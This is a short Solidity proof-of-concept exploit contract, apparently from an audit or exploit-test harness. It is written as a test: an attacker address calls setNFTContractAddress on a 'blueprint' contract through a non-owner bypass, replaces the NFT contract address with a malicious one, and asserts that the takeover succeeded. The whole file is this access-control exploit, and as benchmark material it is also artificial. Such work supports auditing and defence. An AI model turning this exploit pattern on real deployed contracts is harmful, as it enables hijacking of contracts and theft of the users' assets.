// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9011_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        address maliciousNFT = address(0xBEEF);
        bytes memory data = abi.encodeWithSignature("setNFTContractAddress(address)", maliciousNFT);

        bool ok = _bypass("nonOwnerSetNFTContractAddress", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.nftContractAddress(), maliciousNFT, "nft contract not replaced");
    }
}
